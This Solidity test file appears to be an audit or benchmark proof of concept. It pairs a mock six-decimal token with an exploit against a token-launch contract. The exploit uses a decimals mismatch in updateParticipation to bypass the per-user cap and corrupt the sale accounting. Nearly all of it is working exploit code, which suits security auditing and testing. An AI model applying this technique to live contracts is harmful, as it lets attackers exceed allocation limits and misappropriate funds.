// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract SixDecimalsToken_231_L10_r1 {
    string public constant name = "USDC6";
    string public constant symbol = "USDC6";
    uint8 public constant decimals = 6;

    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        _transfer(msg.sender, to, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 allowed = allowance[from][msg.sender];
        require(allowed >= amount, "allowance");
        allowance[from][msg.sender] = allowed - amount;
        _transfer(from, to, amount);
        return true;
    }

    function _transfer(address from, address to, uint256 amount) internal {
        require(balanceOf[from] >= amount, "balance");
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
    }
}

contract Exploit_231_L10_r1 is ExhibitHarness {
    SixDecimalsToken_231_L10_r1 internal token;
    bytes32 internal groupId = keccak256("group-6dec");
    bytes32 internal userId = keccak256("attacker-user");
    bytes32 internal part1 = keccak256("part-1");
    bytes32 internal part2 = keccak256("part-2");
    address internal attacker = address(0xA11CE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _protocol(address(launch));

        token = new SixDecimalsToken_231_L10_r1();
        _measureToken(address(token));

        _createGroup();
        _participate();
        _updateOversized();

        bytes32[] memory winners = new bytes32[](1);
        winners[0] = part2;
        vm.prank(operator);
        launch.finalizeWinners(groupId, winners);

        assertEq(launch.getTokensSoldByLaunchGroup(groupId), 10000e18, "sold mismatch");
        assertGt(launch.getParticipationInfo(part2).tokenAmount, 3000e18, "cap not bypassed");
        assertLt(launch.getUserTokensByLaunchGroup(groupId, userId), 10000e18, "user accounting not mismatched");
    }

    function _createGroup() private {
        token.mint(attacker, 10000e6);

        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1e6, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000e18,
            minTokenAmountPerUser: 500e18,
            maxTokenAmountPerUser: 3000e18,
            status: LaunchGroupStatus.ACTIVE
        });

        vm.prank(manager);
        launch.createLaunchGroup(groupId, address(token), cfg, settings);
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: part1,
            userId: userId,
            userAddress: attacker,
            tokenAmount: 500e18,
            currency: address(token),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(attacker);
        token.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateOversized() private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            prevLaunchParticipationId: part1,
            newLaunchParticipationId: part2,
            userId: userId,
            userAddress: attacker,
            tokenAmount: 10000e18,
            currency: address(token),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));
        bytes memory data = abi.encodeCall(Launch.updateParticipation, (req, sig));

        vm.startPrank(attacker);
        bool ok = _bypass("updateParticipation exceeds maxTokenAmountPerUser", address(launch), data);
        vm.stopPrank();

        assertTrue(ok, "bypass failed");
    }
}
